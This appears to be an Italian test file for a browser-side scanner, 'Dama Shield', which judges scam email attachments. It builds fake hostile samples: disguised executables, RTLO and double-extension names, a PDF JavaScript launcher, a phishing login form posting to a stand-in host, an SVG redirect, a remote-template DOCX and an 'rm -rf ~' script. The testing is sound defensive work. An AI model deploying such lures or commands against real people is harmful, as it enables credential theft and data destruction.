// Prove del controllo dei file di Dama Shield: file costruiti qui, come quelli che arrivano nelle truffe vere.
// bun test prove/
import { describe, expect, test } from "bun:test";
import { deflateRawSync, inflateRawSync } from "node:zlib";
import { analizzaFile, estensioni, tipoVero, impronta } from "../public/js/file.js";

const te = new TextEncoder();
const gonfia = async (b) => new Uint8Array(inflateRawSync(b));
/** prepara il file come lo legge il browser: testa, coda e lettura a pezzi */
const comeFile = (nome, b) => ({ nome, dimensione: b.length, testa: b.subarray(0, 8 * 1024 * 1024), coda: b.subarray(Math.max(0, b.length - 70 * 1024)), codaDa: Math.max(0, b.length - 70 * 1024), leggi: async (da, a) => b.subarray(da, Math.min(a, b.length)) });
const prova = (nome, b) => analizzaFile(comeFile(nome, b), gonfia);

/** un vero archivio ZIP: voci { nome, dati, comprimi, password } */
function zip(voci) {
  const parti = [], centrale = []; let pos = 0;
  for (const v of voci) {
    const nome = te.encode(v.nome), dati = typeof v.dati === "string" ? te.encode(v.dati) : v.dati || new Uint8Array(0), comp = v.comprimi ? new Uint8Array(deflateRawSync(dati)) : dati;
    const flag = (v.password ? 1 : 0) | 0x800, metodo = v.comprimi ? 8 : 0;
    const l = new DataView(new ArrayBuffer(30)); l.setUint32(0, 0x04034b50, true); l.setUint16(4, 20, true); l.setUint16(6, flag, true); l.setUint16(8, metodo, true); l.setUint32(18, comp.length, true); l.setUint32(22, dati.length, true); l.setUint16(26, nome.length, true);
    parti.push(new Uint8Array(l.buffer), nome, comp);
    const c = new DataView(new ArrayBuffer(46)); c.setUint32(0, 0x02014b50, true); c.setUint16(4, 20, true); c.setUint16(6, 20, true); c.setUint16(8, flag, true); c.setUint16(10, metodo, true); c.setUint32(20, comp.length, true); c.setUint32(24, dati.length, true); c.setUint16(28, nome.length, true); c.setUint32(42, pos, true);
    centrale.push(new Uint8Array(c.buffer), nome); pos += 30 + nome.length + comp.length;
  }
  const dimC = centrale.reduce((s, x) => s + x.length, 0), e = new DataView(new ArrayBuffer(22)); e.setUint32(0, 0x06054b50, true); e.setUint16(8, voci.length, true); e.setUint16(10, voci.length, true); e.setUint32(12, dimC, true); e.setUint32(16, pos, true);
  const tutto = [...parti, ...centrale, new Uint8Array(e.buffer)], out = new Uint8Array(tutto.reduce((s, x) => s + x.length, 0)); let i = 0; for (const x of tutto) { out.set(x, i); i += x.length; } return out;
}
const EXE = (() => { const b = new Uint8Array(4096); b.set([0x4d, 0x5a, 0x90, 0x00]); b.set(te.encode("This program cannot be run in DOS mode."), 78); return b; })();
const PDF_PULITO = te.encode("%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj\n3 0 obj << /Type /Annot /Subtype /Link /A << /S /URI /URI (https://www.poste.it/) >> >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n");
const PDF_JS = te.encode("%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert('ciao'); this.exportDataObject({cName:'a.exe', nLaunch:2});) >> endobj\n3 0 obj << /Type /Filespec /EF << /F 4 0 R >> /Type /EmbeddedFile >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n");
const PDF_LINK = te.encode("%PDF-1.4\n1 0 obj << /Type /Annot /A << /S /URI /URI (http://poste-italiane.verifica-conto.xyz/login) >> >> endobj\n%%EOF\n");
const JPEG = (() => { const b = new Uint8Array(2000); b.set([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46]); return b; })();
const HTML_LOGIN = te.encode(`<!DOCTYPE html><html><head><title>Accedi - Poste Italiane</title></head><body><form action="https://raccolta-dati.example.top/p.php" method="post"><input name="u"><input type="password" name="p"><button>Accedi</button></form><script>var x=atob("aGVsbG8=");</script></body></html>`);
const SVG_JS = te.encode(`<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="location.href='https://truffa.example.xyz'"><script>document.write(unescape('%3C'))</script></svg>`);
const SVG_OK = te.encode(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4" fill="red"/></svg>`);
const DOCX = (macro = false, esterno = false) => zip([
  { nome: "[Content_Types].xml", dati: `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>`, comprimi: true },
  { nome: "word/document.xml", dati: "<w:document><w:body><w:p><w:r><w:t>Fattura n. 123</w:t></w:r></w:p></w:body></w:document>", comprimi: true },
  { nome: "word/_rels/settings.xml.rels", dati: esterno ? `<?xml version="1.0"?><Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://modelli-malevoli.example/t.dotm" TargetMode="External"/></Relationships>` : `<?xml version="1.0"?><Relationships></Relationships>`, comprimi: true },
  ...(macro ? [{ nome: "word/vbaProject.bin", dati: new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 1, 2, 3]) }] : []),
]);

describe("il nome del file", () => {
  test("estensioni vere e finte", () => {
    expect(estensioni("fattura.pdf.exe")).toEqual({ ext: "exe", finta: "pdf", spazi: false });
    expect(estensioni("Foto.JPG").ext).toBe("jpg");
    expect(estensioni("bolletta.pdf             .scr").spazi).toBe(true);
  });
  test("doppia estensione: pericolo", async () => { const r = await prova("Fattura_dicembre.pdf.exe", EXE); expect(r.livello).toBe("pericolo"); expect(r.motivi[0].testo).toContain("doppia estensione"); });
  test("lettere al contrario nel nome (RTLO): pericolo", async () => { const r = await prova("fattura\u202Efdp.exe", EXE); expect(r.livello).toBe("pericolo"); expect(r.motivi.some((m) => m.testo.includes("al contrario"))).toBe(true); });
  test("tanti spazi prima dell'estensione", async () => { const r = await prova("documento.pdf                    .scr", EXE); expect(r.livello).toBe("pericolo"); });
});

describe("che cosa c'è davvero dentro", () => {
  test("riconosce i tipi dai primi byte", () => {
    expect(tipoVero(EXE)).toBe("exe"); expect(tipoVero(PDF_PULITO)).toBe("pdf"); expect(tipoVero(JPEG)).toBe("jpeg"); expect(tipoVero(zip([{ nome: "a.txt", dati: "ciao" }]))).toBe("zip");
    expect(tipoVero(HTML_LOGIN)).toBe("html"); expect(tipoVero(SVG_OK)).toBe("svg"); expect(tipoVero(te.encode("#!/bin/sh\nrm -rf ~\n"))).toBe("script"); expect(tipoVero(te.encode("Ciao, ecco la lista della spesa: pane, latte.\n"))).toBe("testo");
  });
  test("un programma travestito da PDF: pericolo", async () => { const r = await prova("Bolletta_Enel.pdf", EXE); expect(r.livello).toBe("pericolo"); expect(r.motivi.some((m) => m.testo.includes("non dice la verità"))).toBe(true); });
  test("un programma travestito da foto: pericolo", async () => { expect((await prova("IMG_2026.jpg", EXE)).livello).toBe("pericolo"); });
  test("un’app Android con il nome cambiato: pericolo", async () => { const apk = zip([{ nome: "AndroidManifest.xml", dati: "x" }, { nome: "classes.dex", dati: "dex\n035" }, { nome: "res/a.png", dati: "x" }]); const r = await prova("Documento_INPS.pdf", apk); expect(r.livello).toBe("pericolo"); expect(r.motivi.some((m) => m.testo.includes("Android"))).toBe(true); });
  test("un APK dichiarato: pericolo e consiglio dello store", async () => { const r = await prova("WhatsApp_Gold.apk", zip([{ nome: "AndroidManifest.xml", dati: "x" }, { nome: "classes.dex", dati: "x" }])); expect(r.livello).toBe("pericolo"); expect(r.consigli.join(" ")).toContain("Google Play"); });
});

describe("documenti", () => {
  test("un PDF normale con un link vero: sicuro", async () => { const r = await prova("menu.pdf", PDF_PULITO); expect(r.livello).toBe("sicuro"); expect(r.link).toContain("https://www.poste.it/"); });
  test("un PDF con codice e un file nascosto: pericolo", async () => { const r = await prova("ordine.pdf", PDF_JS); expect(r.livello).toBe("pericolo"); expect(r.motivi.map((m) => m.testo).join(" ")).toContain("JavaScript"); });
  test("un PDF con un link truffa: almeno attenzione", async () => { const r = await prova("avviso.pdf", PDF_LINK); expect(["attenzione", "pericolo"]).toContain(r.livello); expect(r.linkControllati[0].livello).not.toBe("sicuro"); });
  test("un Word normale: sicuro", async () => { const r = await prova("contratto.docx", DOCX()); expect(r.livello).toBe("sicuro"); expect(r.descrizione).toBe("un documento Office"); });
  test("un Word con macro nascoste in un .docx: attenzione", async () => { const r = await prova("fattura.docx", DOCX(true)); expect(r.livello).toBe("attenzione"); expect(r.motivi[0].testo).toContain("macro"); });
  test("un .docm: attenzione per le macro", async () => { const r = await prova("fattura.docm", DOCX(true)); expect(["attenzione", "pericolo"]).toContain(r.livello); });
  test("un Word che scarica un modello da internet: pericolo", async () => { const r = await prova("curriculum.docx", DOCX(false, true)); expect(r.livello).toBe("pericolo"); expect(r.motivi[0].testo).toContain("scarica da internet"); });
  test("pagina di accesso falsa allegata: pericolo", async () => { const r = await prova("Poste_Avviso.html", HTML_LOGIN); expect(r.livello).toBe("pericolo"); expect(r.motivi[0].testo).toContain("password"); });
  test("un HTML travestito da PDF: pericolo", async () => { expect((await prova("ricevuta.pdf", HTML_LOGIN)).livello).toBe("pericolo"); });
  test("SVG con codice: pericolo; SVG normale: sicuro", async () => { expect((await prova("logo.svg", SVG_JS)).livello).toBe("pericolo"); expect((await prova("logo.svg", SVG_OK)).livello).toBe("sicuro"); });
});

describe("archivi", () => {
  test("ZIP con un programma dentro: pericolo", async () => { const r = await prova("foto_vacanze.zip", zip([{ nome: "foto1.jpg", dati: JPEG }, { nome: "foto2.jpg.exe", dati: EXE }])); expect(r.livello).toBe("pericolo"); expect(r.dentro).toContain("foto2.jpg.exe"); });
  test("ZIP con password e un programma: pericolo", async () => { const r = await prova("pratica.zip", zip([{ nome: "pratica.js", dati: "var a=1", password: true }])); expect(r.livello).toBe("pericolo"); expect(r.motivi.map((m) => m.testo).join(" ")).toContain("password"); });
  test("ZIP con password e solo documenti: attenzione", async () => { const r = await prova("documenti.zip", zip([{ nome: "estratto.pdf", dati: PDF_PULITO, password: true }])); expect(r.livello).toBe("attenzione"); });
  test("ZIP normale con foto: sicuro", async () => { const r = await prova("foto.zip", zip([{ nome: "a.jpg", dati: JPEG }, { nome: "b.jpg", dati: JPEG, comprimi: true }])); expect(r.livello).toBe("sicuro"); expect(r.dentro.length).toBe(2); });
});

describe("file innocui", () => {
  test("una foto: sicuro, con il consiglio sul QR", async () => { const r = await prova("IMG_0001.jpg", JPEG); expect(r.livello).toBe("sicuro"); expect(r.consigli.join(" ")).toContain("QR"); });
  test("un testo con un link truffa: attenzione", async () => { const r = await prova("leggimi.txt", te.encode("Ciao, il tuo conto è sospeso: entra qui http://intesa-sanpaolo-sicurezza.top/login per sbloccarlo")); expect(["attenzione", "pericolo"]).toContain(r.livello); });
  test("l'impronta SHA-256 è quella giusta", async () => { expect(await impronta(te.encode("abc"))).toBe("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"); });
});
